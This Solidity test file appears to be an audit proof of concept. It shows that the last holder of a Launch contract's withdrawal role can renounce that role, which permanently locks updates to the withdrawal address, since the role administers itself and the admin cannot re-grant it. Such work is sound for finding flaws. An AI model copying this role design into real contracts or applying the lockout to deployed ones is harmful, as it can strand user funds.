// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address withdrawalAddr = testWithdrawalAddress;
        _attacker(withdrawalAddr);

        // Probe before: withdrawal role can update withdrawal address
        vm.prank(withdrawalAddr);
        (bool okBefore,) = _probe(
            "setWithdrawalAddress",
            address(launch),
            abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0x5555))
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: last withdrawal role member renounces itself
        vm.prank(withdrawalAddr);
        launch.renounceRole(Launch.WITHDRAWAL_ROLE, withdrawalAddr);

        // Verify role is unassigned
        assertFalse(launch.hasRole(Launch.WITHDRAWAL_ROLE, withdrawalAddr), "role still held");

        // Probe after: fresh call must revert
        vm.prank(withdrawalAddr);
        (bool okAfter,) = _probe(
            "setWithdrawalAddress",
            address(launch),
            abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0x6666))
        );
        assertFalse(okAfter, "after probe succeeded");

        // Verify admin cannot re-grant (role admin is WITHDRAWAL_ROLE itself)
        vm.prank(admin.addr);
        (bool regrantOk,) = address(launch).call(
            abi.encodeWithSelector(
                bytes4(keccak256("grantRole(bytes32,address)")), Launch.WITHDRAWAL_ROLE, address(0x7777)
            )
        );
        assertFalse(regrantOk, "admin could re-grant");
    }
}
